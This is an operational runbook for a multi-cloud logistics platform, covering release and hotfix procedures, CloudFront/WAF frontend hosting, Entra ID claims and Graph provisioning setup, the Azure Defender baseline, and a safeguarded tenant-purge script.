# Operational Runbook

Logistics & Cargo Management System — platform operations guide.

## Environments

| Environment | AWS Account | Region | Notes |
|---|---|---|---|
| dev | — | eu-west-1 | Aurora auto-pause enabled |
| staging | — | eu-west-1 | Aurora auto-pause enabled |
| prod | — | eu-west-1 | No auto-pause; DR replication to eu-central-1 |

---

## Common Operations

- **Tail Lambda logs:** `aws logs tail /aws/lambda/logistics-<service>-prod --follow`
- **Check alarms:** AWS CloudWatch → Alarms → `logistics-*`
- **Dashboard:** CloudWatch → Dashboards → `logistics-prod-overview`

---

## Release Procedures

### Normal release to staging

Create and push an RC tag from a commit that has a green CI run on `main`:

```bash
git tag v1.2.3-rc1 <sha>
git push origin v1.2.3-rc1
```

Only members of `@{org}/release-managers` can push `v*` tags (GitHub tag protection ruleset).
The deploy pipeline resolves the CI artifact for the tagged commit SHA — the tag push will fail
at the `resolve-artifact` step if no successful CI run exists for that commit.

### Normal release to prod

After staging smoke tests pass, push the stable tag:

```bash
git tag v1.2.3 <sha>
git push origin v1.2.3
```

The `deploy-prod` job requires `smoke-staging` to have passed on the same workflow run. A
read-only `smoke-prod` job (GET /health + unauthenticated-401 checks + 2s SLA) then runs after
the prod deploy and fails the pipeline loudly if prod came up unhealthy.

> **Azure infra** has its own pipeline (`terraform-azure.yml`, dev→staging→prod, OIDC) — see
> `docs/project docs/18_cicd_pipeline.md` → "Azure deployment pipeline".

### Post-prod observation window

After every prod deploy, watch CloudWatch for **5 minutes**:

1. Open the `logistics-prod-overview` CloudWatch dashboard
2. Check: Lambda Errors (all functions) — should remain at 0
3. Check: API Gateway 5xx Errors — should remain at 0
4. Check: SQS DLQ — all queues should have 0 visible messages

If alarms fire within the window, initiate rollback immediately (see below).
If all metrics are green at 5 minutes, deployment is complete — no further action needed.

---

## Frontend Deployment & Go-Live

The frontend is a static Vite/React SPA served as **S3 (private) + CloudFront (CDN)** — the cost-effective, scalable, resilient, highly-available pattern. All of it is in Terraform (`infrastructure/aws/modules/cloudfront/`) and CI (`.github/workflows/frontend-ci.yml`); the design is complete, so go-live is **provisioning + DNS/cert + secrets**, not new code.

> **Azure alternative:** the same SPA can deploy to **Blob static site + Front Door Standard** — see `infrastructure/azure/` (root stack + `modules/frontend`) and its `README.md`. Same `frontend/dist/` artifact, different target cloud. Cost: `docs/azure_cost_model.md`.

> **Backend cloud portability (`CLOUD_PROVIDER`):** the backend selects its cloud at runtime via the `CLOUD_PROVIDER` env var (`aws` default | `azure`). Cloud SDKs live only behind the ports in `shared/providers/` — `KeyProvider` (crypto/KMS), `StorageProvider` (object storage), `SecretsProvider` (Secrets Manager), `EventProvider` (EventBridge), `QueueProvider` (SQS), `EmailProvider` (SES) — each with an AWS adapter today. Presigned uploads use a cloud-neutral **PUT** contract (`{ upload_url, upload_method, upload_headers }`) that both S3 and Azure Blob satisfy. X-Ray tracing is behind a shim (`shared/observability.py::init_tracing`, called at each Lambda's module load; no-op when `CLOUD_PROVIDER != "aws"`). To port a touchpoint to Azure: add the `shared/providers/azure/*` adapter and set `CLOUD_PROVIDER=azure` + the Azure-side env vars (`ENCRYPTION_KEY_VAULT_KEY_ID`, `BLOB_CONTAINER_NAME`, …). The one remaining boto3 touchpoint is **Cognito** (auth) — migrated behind the same pattern, but it also needs a token-claim mapping + user migration to Entra, so it's scoped separately rather than a drop-in adapter. See `docs/project docs/02_shared_utilities.md` → "shared/providers/" and `infrastructure/azure/README.md`.

```
Browser ──TLS──▶ CloudFront (global edge, PriceClass_100)
                   │  OAC (signed origin reads)
                   ▼
                 S3 bucket (private, versioned, SSE)  ← CI `aws s3 sync dist/`
```

**Why this meets the four goals** (for reference):
- **Cost** — no servers; S3 pennies/GB + CloudFront egress; `PriceClass_100` (US/EU edges only); hashed assets cached `immutable` for 1 year so origin GETs + invalidations are near-zero (only `/index.html` is invalidated per deploy). Scales to ~$0 at idle.
- **Scalable** — CloudFront absorbs any spike with no capacity planning; S3 throughput is effectively unlimited.
- **Resilient** — S3 11-nines durability + versioning (instant rollback); CI uploads hashed assets first and `index.html` last so no user ever gets a half-updated app; private bucket + OAC (no public exposure).
- **HA** — S3 + CloudFront are multi-AZ/global managed services; no single server to fail. SPA deep-links survive via `custom_error_response` 403/404 → `/index.html` (200).

### What's already implemented (verified)
- Private, versioned, SSE-encrypted S3 origin; all public access blocked; CloudFront reads via **OAC**.
- CloudFront: HTTP/2+3, IPv6, `redirect-to-https`, TLS1.2_2021, compression, security-headers policy incl. CSP (`connect-src` scoped to the API Gateway + Cognito domains), cache policies (immutable assets vs. no-cache `index.html`), SPA fallback.
- **ACM cert in us-east-1** (CloudFront requirement) via the `aws.us_east_1` provider alias, DNS-validated through Route 53 — handled automatically by the module.
- Route 53 apex + `*.domain` wildcard A-alias records (wildcard backs tenant subdomains).
- **WAFv2 Web ACL** attached to the distribution (rate limit + AWS IP reputation + common rule set + known-bad-inputs) — see "DDoS & attack protection" below.
- CI deploy job (`deploy`): OIDC auth (no static keys), gated to `push` on `main` + the `prod` GitHub Environment (approval-capable; shared with the backend so one set of reviewers gates both), builds with prod `VITE_*`, syncs assets `immutable`, uploads `index.html` `no-cache`, invalidates `/index.html`.
- Module outputs: `distribution_id`, `distribution_domain`, `s3_bucket_name`, `s3_bucket_arn`, `waf_web_acl_arn`.

> **Note:** the Terraform has **not been `apply`'d** yet (see "Open infrastructure decisions"), and the CloudFront module is **gated on `route53_zone_id`** (`count = var.route53_zone_id != "" ? 1 : 0`) — it creates nothing until a hosted zone is supplied.

### One-time go-live — prerequisites
1. **Register / delegate the domain** and create a **Route 53 hosted zone** for it. Note the zone ID.
2. Set these in the prod tfvars (or TF Cloud/CI variables):
   - `domain_name` = e.g. `app.shipx.example`
   - `route53_zone_id` = the hosted-zone ID from step 1
   - `frontend_price_class` = `PriceClass_100` (default; bump to `PriceClass_200/All` only if you need edges beyond US/EU)
3. **OIDC deploy role** (`infrastructure/aws/modules/iam-oidc`): ensure the GitHub Actions deploy role used for the frontend has `s3:PutObject`/`s3:DeleteObject` on the frontend bucket and `cloudfront:CreateInvalidation` on the distribution. (The frontend workflow reads `FRONTEND_DEPLOY_ROLE_ARN` separately from the backend's `AWS_DEPLOY_ROLE_ARN` — either extend the existing role's policy to cover the frontend bucket/distribution, or add a dedicated role.)

### One-time go-live — provision
```bash
cd infrastructure/aws
terraform plan  -var-file=prod.tfvars   # review: S3 bucket, CloudFront dist, ACM cert, Route53 records
terraform apply -var-file=prod.tfvars   # ACM DNS validation can take a few minutes
terraform output                        # grab cloudfront distribution_id + s3_bucket_name
```

### One-time go-live — CI secrets (GitHub → repo/Environment `production`)
| Secret | Value |
|---|---|
| `FRONTEND_DEPLOY_ROLE_ARN` | OIDC role ARN (s3:PutObject + cloudfront:CreateInvalidation) |
| `FRONTEND_S3_BUCKET` | `terraform output … s3_bucket_name` |
| `FRONTEND_CLOUDFRONT_ID` | `terraform output … distribution_id` |
| `VITE_API_BASE_URL` | prod API Gateway URL |
| `VITE_COGNITO_USER_POOL_ID` / `VITE_COGNITO_CLIENT_ID` | prod Cognito |
| `VITE_ENVIRONMENT` | `production` |

### First + ongoing deploys
- **First deploy:** push to `main` (or re-run the `frontend-ci` workflow). The `deploy` job builds with the prod `VITE_*`, syncs to S3, invalidates `/index.html`. Verify at `https://<domain_name>` — hard-refresh, confirm a deep link (e.g. `/admin/users`) loads, and that API/Cognito calls succeed (CSP allows only the configured domains).
- **Ongoing:** every push to `main` touching `frontend/**` redeploys automatically (path-filtered; backend-only changes don't trigger it).

### Rollback
- Fastest: re-run the `frontend-ci` workflow on the last-good commit (rebuilds + re-syncs).
- Or restore prior object versions from the versioned bucket, then `aws cloudfront create-invalidation --paths "/index.html"`.

### DDoS & attack protection (what's in place)
The frontend has defence in depth across layers:
- **AWS Shield Standard** — automatic + free on every CloudFront distribution; absorbs L3/L4 (network/transport) DDoS (SYN floods, reflection, etc.). No config needed.
- **WAFv2 Web ACL** (`aws_wafv2_web_acl.frontend`, scope `CLOUDFRONT`, us-east-1) — now attached via `web_acl_id`. Rules, in order:
  1. **Rate limit** (`var.waf_rate_limit`, default 2000 req/IP/5min) → **block** — the primary layer-7 DDoS / brute-force control. Raise for offices behind a shared NAT; lower to tighten.
  2. **Amazon IP reputation list** — blocks known bot/recon/DDoS source IPs.
  3. **Common rule set** — XSS, LFI, protocol/size abuse (safe on this static-asset origin).
  4. **Known bad inputs** — known exploit signatures (Log4Shell, path traversal, host-header injection).
  - Each rule + the ACL emit CloudWatch metrics with sampled requests (tune thresholds / spot false positives from the WAF console). Cost ≈ $5/mo (ACL) + ~$1/rule/mo + $0.60 per million requests.
- **Private origin** — S3 is reachable only via CloudFront OAC; there is no public bucket URL to attack directly.

**API layer (API Gateway + Lambda):** the API is an **HTTP API (v2)**, which **cannot take a WAFv2 ACL directly** (WAF supports REST/v1 APIs, ALB, AppSync, Cognito, CloudFront — not HTTP APIs). Its protections today: **Shield Standard** (automatic), **stage throttling** (`throttling_rate_limit = 50` req/s, `throttling_burst_limit = 100` in `api-gateway/main.tf`), Lambda reserved-concurrency ceilings, and per-tenant metering/quota. If you later want full L7 WAF on the API, the standard pattern is to **front API Gateway with its own CloudFront distribution** and attach a `REGIONAL`→`CLOUDFRONT` WAF there (a deliberate follow-up, not required for launch).

**Monitoring:** add a CloudWatch alarm on the WAF `BlockedRequests` metric (sudden spikes = an active attack or a too-tight rate limit); sampled requests in the WAF console show what's being blocked.

### Other hardening (optional)
- Code-split the ~937 kB single JS chunk for faster first paint (known item, not a blocker).
- For high-value launches under sustained attack, **AWS Shield Advanced** (paid) adds L7 DDoS cost protection + a response team.

---

## Azure deployment — required one-time setup (Entra auth)

> **What is manual, and how often (ADR-014, 2026-12-06).** Entra is set up **once per environment**; after that,
> deploys and rebuilds need nothing in Entra or the portal. Sign-in claims go through the environment's **Front Door
> hostname** (`https://<front door host>/token-claims`), which survives a rebuild, and every deploy checks that Entra
> still calls it (`scripts/reconcile_entra_claims_url.py`, failing with the exact fix if not).
>
> | Environment | Status | One-time step | Later deploys / rebuilds |
> |---|---|---|---|
> | **dev** | Entra live (CIAM tenant `062cb98d-…`) | Set the claims resource app's Application ID URI to `api://shipx-dev-fde-a3d7cufpbwgwcgc2.z03.azurefd.net/bc01467b-2122-41be-ae25-c678d9248c16` (Entra admin center → App registrations → All applications → `bc01467b-…` → Expose an API → Application ID URI → Edit), then deploy: the pipeline switches the extension | Nothing |
> | **staging, demo, prod** | Entra not configured (tfvars commented out) | The environment's whole Entra setup below, once, by a directory admin, when the environment is first enabled; it includes the identifier URI `api://<that env's front door host>/<resource app id>` | Nothing |
>
> The step comes back only if an environment's Front Door **endpoint** is renamed or deleted (new hostname); normal
> deploys and destroy/apply rebuilds keep it. **Use a separate CIAM tenant for prod** (its real users isolated from
> test accounts; one `shipx-token-claims` extension per tenant, and the deploy never takes over another environment's
> extension). Staging and demo may share a non-production tenant only with distinct extension names (`EXT_NAME`).
>
> Why the pipeline cannot do the identifier URI itself: on CIAM that needs `Application.ReadWrite.All` (edit any app,
> declined as too broad), because an app cannot be made the owner of another app there, so the narrow
> `Application.ReadWrite.OwnedBy` does not apply. The pipeline holds only `CustomAuthenticationExtension.ReadWrite.All`.

**Applies only when `DEPLOY_CLOUD=azure`.** The Azure pipeline deploys everything except **one**
Entra-tenant step that has **no Terraform/azuread resource** and that the Contributor deploy identity
cannot perform. **Login is broken until it's done** — the deploy succeeds (the claims provider runs
as a Container App on the shared image and reads tenant_id/role from the ShipX DB), but Entra never
calls it, so tokens carry no `tenant_id`/`role` and every request resolves as an unprivileged
`customer` (platform admin included). Do this once per Entra tenant, after the first
`deploy-azure.yml` run has created the resources. Full context: `infrastructure/azure/README.md`
→ "Entra tenant setup" + "Token claims on CIAM".

> No Microsoft Graph permission grant is needed — the claims provider reads `tenant_user` by the
> Entra `oid` (persisted in `cognito_sub` by the user migration), not the directory. The earlier
> `User.Read.All` grant is **not** part of this flow.

**Prerequisite (done by the tenant admin, before the step below):** an Entra External ID tenant +
SPA app registration exist, `scripts/setup_entra_platform_admin.sh` has been run (creates the
`platform_admin` group + the first admin), and the user migration (`scripts/migrate_users_to_entra.py`)
has provisioned tenant users (it stamps each one's Entra `oid` into `tenant_user.cognito_sub`, which
is how the claims provider resolves them). Set the deploy tfvars — `auth_provider="azure"`,
`oidc_jwks_url`/`oidc_audience`, **`entra_platform_admin_group_id`** (the `platform_admin` group id —
this is what makes the platform admin resolve), and `entra_claims_*` for the claims provider — so a
deploy wires them into the API/claims containers. (`ENTRA_TENANT_ID_CLAIM`/`ENTRA_ROLE_CLAIM` stay at
their `tenant_id`/`role` defaults.)

**Run the setup script — it does all of it, idempotently:**

```bash
az login                                    # a user who can manage app regs + grant consent
# from a checkout with Terraform initialised for the target env (it auto-reads the
# claims endpoint + frontend URL from `terraform output`):
./scripts/setup_entra_claims_provider.sh
#   or pass values explicitly:
#   SPA_APP_ID=<spa client id> CLAIMS_ENDPOINT=https://<app>.azurecontainerapps.io/ \
#   FRONTEND_URL=https://<frontdoor-host> ./scripts/setup_entra_claims_provider.sh
```

`scripts/setup_entra_claims_provider.sh` (idempotent — safe to re-run) performs every tenant step
the pipeline can't:

1. Registers the **`/auth/callback` redirect URI under the `publicClient` platform** — and removes it
   from the `spa` platform if an earlier run put it there. **The platform type is the part that
   matters.** ShipX redeems the auth code in the backend (BFF, `services/auth/handler.py::_callback`)
   with PKCE and no client secret, which is a public-client redemption. Registered as `spa`, Entra
   then *requires* a cross-origin redemption and rejects the backend with
   `AADSTS9002327`; adding an `Origin` header to satisfy that fails the other way with
   `AADSTS9002326`. Only `publicClient` works, and it must not be in both.
2. Ensures the **resource app** the extension authenticates to (exposes
   `CustomAuthenticationExtensions.Receive.Payload`; its appId is the `aud` the claims provider
   validates — `services/entra_token_claims/security.py`).
3. Creates/reconciles the **onTokenIssuanceStart custom authentication extension** pointing at the
   claims Container App, emitting `tenant_id` + `role`.
4. **Binds** it to the SPA app via an `authenticationEventListener` (so Entra calls it every sign-in).
5. Best-effort **admin-consent** (prints the portal "Grant permission" fallback if a click is needed).
6. Prints the exact **`entra_claims_caller_audience` / `_issuer` / `_jwks_url`** tfvars to set — then
   re-run `deploy-azure.yml` so the claims container validates the inbound token with those values.

**The claims address after a rebuild (2026-12-06).** A rebuilt Container Apps environment gets a new random default
domain, so the claims app's address changes (`…niceflower-e336bb33…` → `…gentlesmoke-b53bc85a…` on dev). Entra kept
calling the deleted address and **every sign-in failed** with `AADSTS1100001` (underlying error `1003027`), surfaced
by the login page as "External service 'Entra' unavailable. 400". The Azure deploy now runs
`scripts/reconcile_entra_claims_url.py` after the apps are rolled: as `shipx-graph-provisioner` it points the
`shipx-token-claims` extension at this deployment's `entra_claims_endpoint_url`. It refuses any address that is not
`https://shipx-<env>-entra-claims.<domain>.azurecontainerapps.io/token-claims`, never takes over an extension that
points at another environment, and **fails the deploy** when it cannot fix the address (a 403 names the missing
permission). **On CIAM the URL cannot change alone** (Graph 400 `DomainNameDoesNotMatch`): the extension's resource id must be
`api://<claims host>/<resource app id>`, so a new host also needs a new identifier URI on that resource app, and on
CIAM the deploy cannot get rights to edit it (an app cannot own another app: "The request is currently not
supported"; `Application.ReadWrite.All` was declined as too broad). **So the claims address is the Front Door host**
(`/token-claims` route to the claims app; `entra_claims_endpoint_url` = `<frontend_url>/token-claims`), which
survives a rebuild: the extension and its resource app are set once and the deploy step only confirms them. The app
id, and so `entra_claims_caller_audience`, never changes. On dev the resource app is
`bc01467b-2122-41be-ae25-c678d9248c16` (named `shipx-token-claims-api`); a second app with the same name
(`021eea21-…`) is not used by sign-in.

**One-time switch to the Front Door address (per environment):** set the resource app's Application ID URI to
`api://<front door host>/<app id>` in the Entra admin center (App registrations → All applications → the app →
Expose an API → Application ID URI → Edit), then run the deploy: it switches the extension's target URL and resource
id together (`CustomAuthenticationExtension.ReadWrite.All` on `shipx-graph-provisioner`). If the URI is not set yet,
the deploy fails and prints exactly what to set. If the script's extension step fails with 403 "AADB2C … required delegated permissions
(CustomAuthenticationExtension.ReadWrite.All)": the Azure CLI cannot hold that scope on CIAM (`az login --scope …`
fails with AADSTS65002, Microsoft's first-party CLI is not preauthorized), and a directory-admin role does not help.
Set the target URL in the Entra admin center (External Identities → Custom authentication extensions →
`shipx-token-claims` → Endpoint configuration) or with Graph PowerShell (`Connect-MgGraph -Scopes
CustomAuthenticationExtension.ReadWrite.All`), and grant the provisioning app's application permission in the portal
(App registrations → `shipx-graph-provisioner` → API permissions → Add → Microsoft Graph → Application →
`CustomAuthenticationExtension.ReadWrite.All` → Grant admin consent); from then on the deploy keeps it current. The Front Door hostname is stable across rebuilds,
so the `/auth/callback` redirect URI does not need the same treatment.

**Manual fix (if the deploy step is not yet permitted):** `CLAIMS_ENDPOINT=https://<claims-app>/token-claims
SKIP_SECRET=1 SKIP_ADMIN=1 ENTRA_TENANT_ID=<ciam-tenant> ENVIRONMENT=<env> ./scripts/setup_entra.sh` (the script now
appends `/token-claims` when it is missing; Entra calls the URL verbatim).

**Accounts when dev is torn down (2026-12-06, owner's decision).** Entra (the CIAM tenant) is not part of the dev
stack, so `terraform destroy` alone left every account ShipX had created there (names and emails) after the data it
belonged to was gone. Both teardowns now remove them first: the deploy's ephemeral teardown and `dev-reaper-azure.yml`
run `.github/actions/purge-entra-users`, which runs `scripts/purge_environment_entra_users.py` inside the stack
through its migrate job (it can reach the private database and holds the Graph credentials). It deletes the Entra
users named by the stack's `tenant_user.cognito_sub` (staff, tenant admins and customers) and its tenants'
`{tenant_id}:{role}` groups, then purges them from Entra's recycle bin.

- **Always kept:** members of the `platform_admin` group (the platform admin, created once by `setup_entra.sh`),
  every `platform_user` subject, and anyone holding an Entra directory role (Global Administrator and the like: the
  people who run the tenant). The platform admin signs in to a fresh dev as before: the role comes from the group.
  When a user's roles cannot be read, the user is kept. **Found live 2026-12-07:** the first `orphans` run listed the
  tenant's Global Administrator (an account no ShipX database names); Entra refused the deletion with 403, so it
  survived, and the run reported failure. The script now keeps directory-role holders itself.
- **Dev only:** the script refuses any `ENVIRONMENT` but `dev`. Staging, demo and prod users leave only through
  ShipX's deactivation and GDPR erasure flows.
- **On failure the stack is kept**, so the database that names the users is not lost; the next run retries. A manual
  reaper run with `force: true` destroys anyway (the users are then left behind; clean up with `mode=orphans`).
- **Recycle bin:** purging deleted users needs `User.DeleteRestore.All` on `shipx-graph-provisioner`; without it they
  stay recoverable until Entra purges them itself after 30 days, which the log reports.
- **Leftovers from before this existed:** `Purge Entra users (dev)` (`entra-purge-dev.yml`, manual) with
  `mode=orphans` deletes every user and ShipX tenant group the running dev stack's database does not reference,
  platform admins kept. Run with `apply=false` first: it lists directory object ids only (never names or emails).
- **A stack deployed before this change** cannot run the script (its image lacks it): the reaper keeps failing for it
  until dev is redeployed, or run the reaper with `force: true`.
- **How the job runs it:** the action sets the migrate job's args to `purge-entra <mode> [apply]` (a
  `docker-entrypoint.sh` command), then restores `migrate`. Plain words only: `az containerapp job update --args`
  takes any `--flag` as its own option, which is why the first live run failed with `unrecognized arguments: --mode
  orphans` (fixed 2026-12-06). A stack whose image predates the `purge-entra` command fails the same way until dev is
  redeployed.

(The portal/Graph `/beta` equivalents are `customAuthenticationExtensions` + `authenticationEventListeners`
under Enterprise apps → Custom authentication extensions, if you ever need to do it by hand.)

> **On CIAM the claims provider's output never reaches the token — and ShipX does not rely on it.**
> Binding the extension only makes Entra **call** the provider. Whether the returned claims land in
> the token is a separate app-level setting (`api.acceptMappedClaims = true` plus each claim declared
> under `optionalClaims` with source `customClaimsProvider`), and on an **Entra External ID (CIAM)**
> tenant that setting **does not work**. Graph accepts the PATCH and reports success; CIAM honours a
> different (service-principal) surface and caps custom claims from `onTokenIssuanceStart`.
>
> Measured on the dev CIAM tenant — the provider was called and returned the right values, and the
> token carried neither:
>
> ```
> claims provider  → Claims issued for oid=b541f352…: {'tenant_id': '530aa7c9…', 'role': 'tenant_admin'}
> issued id_token  → [...'groups','iat','iss','name','nbf','nonce','oid',...]
>                    has tenant_id=False  has role=False  has oid=True
> ```
>
> **Resolution (PR #75):** `shared/auth.py::resolve_identity_from_db` resolves `tenant_id` + `role`
> from `tenant_user` by the token's `oid` — the same authoritative row the claims provider reads —
> cached 60s per subject with negative caching, and consulted *only* when the token lacks the claim.
> `/v1/auth/callback` and `/v1/auth/refresh` also return them so the SPA can build its session.
> Sign-in therefore works whether or not steps 2–5 above succeed. Step 4b is retained only because
> it is harmless and *is* effective on a workforce (non-CIAM) tenant.
>
> A consequence worth knowing: on CIAM the `*-entra-claims` Container App is **not load-bearing**. It
> is kept for workforce-tenant parity and as a second source of truth; it could be retired for a
> CIAM-only deployment.

**Verify:** sign in via the SPA and confirm the dashboard loads. Decoding the **id_token** is still
useful, but expect `tenant_id`/`role` to be **absent** on CIAM — presence of `oid` is what matters:

```bash
python3 -c "import sys,json,base64; p=sys.argv[1].split('.')[1]; p+='='*(-len(p)%4); \
print(sorted(json.loads(base64.urlsafe_b64decode(p)).keys()))" '<id_token>'
```

If sign-in fails with `JWT is missing required claims (sub|oid / tenant id)`, the DB resolution did
not find the user. Check the API logs for `Identity resolution failed for subject <oid>` and confirm
a `tenant_user` row exists with `id` = that `oid` **and** `status = 'active'`
(`tenant_user.id` *is* the Entra `oid`). This step persists across deploys and does not need
repeating.

**Rollback / cloud switch:** flipping `DEPLOY_CLOUD` back to `aws` returns auth to Cognito with no
Entra dependency; the Entra objects can stay in place, dormant.

### Graph provisioning app (tenant creation / user provisioning)

Creating a tenant provisions its initial admin as an Entra user via Microsoft Graph
(`EntraIdentityProvider`). On a CIAM setup the Container App's **managed identity cannot do this** —
it lives in the subscription's home tenant and is single-tenant, so it can't mint a Graph token for
the CIAM tenant (`DefaultAzureCredential` fails; `POST /v1/platform/tenants` → `500 Could not create
tenant`). Provision a dedicated confidential app **in the CIAM tenant**:

**Use `scripts/setup_entra_auth.sh`** — it does steps 1–2 idempotently, *verifies* consent rather
than trusting the command's exit code, and prints the tfvars to set:

```bash
az login --tenant <CIAM tenant id> --allow-no-subscriptions
ENTRA_TENANT_ID=<CIAM tenant id> ./scripts/setup_entra_auth.sh
#   DRY_RUN=1    report intended changes only
#   SKIP_SECRET=1 reconcile permissions without rotating the secret
```

It refuses to run unless the logged-in tenant matches `ENTRA_TENANT_ID`, because ShipX spans two
tenants (the subscription's workforce tenant and the CIAM tenant) and configuring the wrong one is
not obviously recoverable.

Equivalent manual steps:

1. Register an app in the CIAM tenant (e.g. `shipx-graph-provisioner`) with these Microsoft Graph
   **Application** permissions, then **Grant admin consent** (app-only — no delegated/user context):
   - `User.ReadWrite.All` — create/update the tenant user
   - `Group.ReadWrite.All` — add them to the `{tenant}:{role}` group
   - `User-PasswordProfile.ReadWrite.All` — **set the initial password.** Microsoft split this out of
     `User.ReadWrite.All`; without it `set_password` fails with
     `403 Authorization_RequestDenied — Insufficient privileges` and activation cannot complete. After
     granting it, **restart the API revision**: the Graph token is cached for ~1h, so the old token
     without the role keeps being used and the 403 appears to persist.
2. Create a **client secret** on that app.
3. Set `entra_graph_tenant_id` (the CIAM tenant id) and `entra_graph_client_id` (the new app's client
   id) in the environment's tfvars.
4. Add the secret as the **GitHub Environment secret `ENTRA_GRAPH_CLIENT_SECRET`** (injected at apply
   via `TF_VAR_entra_graph_client_secret` — never committed), then re-run `deploy-azure.yml` so the
   API/worker/job containers pick up `ENTRA_GRAPH_CLIENT_ID` + the secret.
5. **Self-service sign-up must be OFF.** ShipX owns signup (company requests onboarding via the ShipX
   form; a platform admin provisions). Left on, the hosted page offers "Create account" and a stranger
   can mint a directory user with no `tenant_user` row — an account that authenticates and resolves to
   nothing. `setup_entra_auth.sh` turns it off; portal path is
   External Identities → User flows → *flow* → Settings → disable sign-up.

With the client id empty, the provider falls back to the managed identity (provisioning stays
disabled but nothing else breaks). This step persists across deploys. **Verify:** provision a tenant
from the platform console; it should return 201 and the admin user should appear in the CIAM tenant.

---

## Azure security baseline (Defender for Cloud)

Microsoft Defender for Cloud scored the subscription **30%**. Remediation policy, set by the
business: **staging, demo and prod must satisfy every recommendation, paid and unpaid. Dev gets only
the controls that are free.**

### Why dev needs its own subscription

Defender plans are enabled and **billed per subscription, not per resource group**. Today everything
— `shipx-tfstate-rg` and `shipx-dev-rg` — lives in one subscription
(`21156c4a-2977-448d-8de2-c523028d2f28`). Enabling the paid plans for prod there would enable and
bill them for dev too, so the stated dev exemption is **not expressible** until dev is separated.
Additional subscriptions under the same billing account are free.

Target layout:

| Subscription | Holds | Defender |
|---|---|---|
| dev | dev + tfstate | Free tier only |
| hardened | staging, demo, prod | All plans Standard |

### Applying it

Subscription-scoped settings live in their own root, `infrastructure/azure/subscription/`, **not** in
the per-environment stack — three environments sharing a subscription would each try to own the same
settings and fight over them on every apply. Apply once per subscription:

```bash
cd infrastructure/azure/subscription
terraform init  -backend-config=environments/hardened.backend.hcl
terraform apply -var-file=environments/hardened.tfvars     # or dev.tfvars
```

It owns the six Defender plans (tier driven by `enable_paid_defender_plans`), the subscription
security contact, and high-severity alert email. The dev tfvars writes tier `Free` **explicitly**
rather than omitting the plans, so a plan enabled by hand in the portal shows up as drift instead of
being silently ignored.

Malware scanning is billed per GB, so `malware_scanning_cap_gb_per_month` (default 500) bounds a
runaway upload.

### Findings deliberately NOT remediated

Three recommendations are wrong for this architecture. Each should carry a Defender **exemption with
a written justification** — leaving them silently red is worse than exempting them on the record.

| Finding | Why | Compensating control |
|---|---|---|
| Private link on the frontend storage account | It is the **SPA static-website** origin behind Front Door **Standard**. Private-link origins need Front Door **Premium** (~$330/mo vs ~$35), and locking it down breaks the public site. It hosts deliberately-public assets. | Front Door origin restriction; no anonymous blob access |
| Private link on the tfstate account | Reached by GitHub Actions runners over the public internet; private link means self-hosted/VNet runners. | Runner IP allowlist + shared-key disabled + Entra-only auth |
| VNet rules on the assets account | The app issues **shared-key SAS URLs that browsers hit directly** (`shared/providers/azure/blob.py`). Default-deny kills every upload/download: the browser comes from the customer's network, not the VNet. Same pattern as S3 presigned URLs. | SAS-only (no anonymous access), short expiry, HTTPS-only; move to user-delegation SAS so access is identity-bound and revocable |

`There should be more than one owner assigned to subscriptions` (High) needs a second human granted
Owner. Terraform could assign it, but hardcoding a person's object id into version control is worse
than an operator action — do it in the portal.

### Still outstanding

- Free-tier environment hardening: Key Vault RBAC (needs *User Access Administrator* on the deploy
  identity — the same prerequisite that keeps `grant_acr_pull = false`), Key Vault firewall + purge
  protection, Key Vault/Service Bus diagnostic logs, Postgres Entra auth.
- Paid environment hardening: private endpoints for Key Vault + Event Grid + assets storage; ACR
  **Premium** (both ACR findings require it — Basic supports neither network rules nor private link).
- Two app-code migrations, each its own PR:
  - **Disable storage shared-key access** — requires `blob.py` to use managed identity *and* switch
    presigned URLs to a **user-delegation SAS**. A credential swap alone is not enough: SAS
    generation currently needs the account key.
  - **Postgres Entra-auth-only** — requires `shared/db.py` to fetch an AAD access token as the
    password per connection.

---

## Purging a tenant (test/abandoned data)

`offboard_tenant` only sets a status — correct for a real customer, but it never
removes data. To actually delete a test or abandoned tenant use
**`scripts/purge_tenant.py`**. A plain `DELETE FROM tenant` cannot work: 26 FKs
reference `tenant(id)` with `ON DELETE RESTRICT`, so Postgres refuses until every
dependent row is gone.

The script derives the delete order from the **live schema** (every table with a
`tenant_id` column, FK graph read from `pg_constraint`, topologically sorted so
children go first), which means tables added by future migrations are picked up
automatically instead of rotting in a hardcoded list.

**Safety:** dry-run is the default and only prints row counts; `--yes` is required
to delete; all deletes run in **one transaction** so any failure rolls back.
The onboarding **lead** is deliberately *not* deleted — it is reopened
(`tenant_id` cleared, `status='new'`) so the company can be re-provisioned.

The database is private (VNet), so run it from inside a container:

```bash
# 1. DRY RUN — always do this first and read the output.
az containerapp exec -g shipx-dev-rg -n shipx-dev-api \
  --command "python3 scripts/purge_tenant.py --email someone@example.com --dry-run"

# 2. Delete, once the dry run looks right.
az containerapp exec -g shipx-dev-rg -n shipx-dev-api \
  --command "python3 scripts/purge_tenant.py --email someone@example.com --yes"
```

`--email` matches `tenant_user.email` **or** `tenant.primary_contact_email`;
`--tenant-id` targets a specific tenant. Both are repeatable.

> `az containerapp exec` needs a TTY — run it from a real terminal, not a script.

**Afterwards:** the Entra directory user is *not* removed (the script only touches
the database). That is usually what you want — it frees the email for
re-provisioning, since the duplicate guard checks `tenant_user`, not the
directory. To remove the directory account too:
`DELETE https://graph.microsoft.com/v1.0/users/<oid>`.

## Hotfix Procedure (break-glass)

Use when a critical bug is in prod and cannot wait for the normal tag-based release cycle.

**Prerequisites:** You must be a member of `@{org}/release-managers`.

### Option A — Tag the hotfix commit directly (preferred)

1. Create and push the hotfix on a branch, get it reviewed and merged to `main`
2. Confirm CI passes on the merge commit
3. Tag directly for prod:
   ```bash
   git tag v1.2.4 <hotfix-sha>
   git push origin v1.2.4
   ```
4. Pipeline deploys; observe the 5-minute window (above)

### Option B — `workflow_dispatch` (last resort, when Option A cannot be used)

This is a break-glass procedure. A **post-incident review is required** after any `workflow_dispatch`
to prod.

1. Go to **Actions → Deploy Pipeline → Run workflow**
2. Select `environment: prod`
3. Provide `run_id`: find the CI Pipeline run ID for the commit you want to deploy
   (Actions tab URL contains the run ID, or use `gh run list --workflow=ci.yml`)
4. Run workflow
5. Observe the 5-minute window (above)
6. File a post-incident review in `docs/adr/` documenting why the normal path was bypassed

---

## RLS credential switchover (migration 060)

The application connects as `logistics_app`, not the Aurora master user. If a
deploy leaves the app unable to reach the database, this is the first thing to
check.

### What is in play

| | role | secret | why |
|---|---|---|---|
| service Lambdas | `logistics_app` | `<prefix>-db-app-password` | DML only, no BYPASSRLS → RLS enforced |
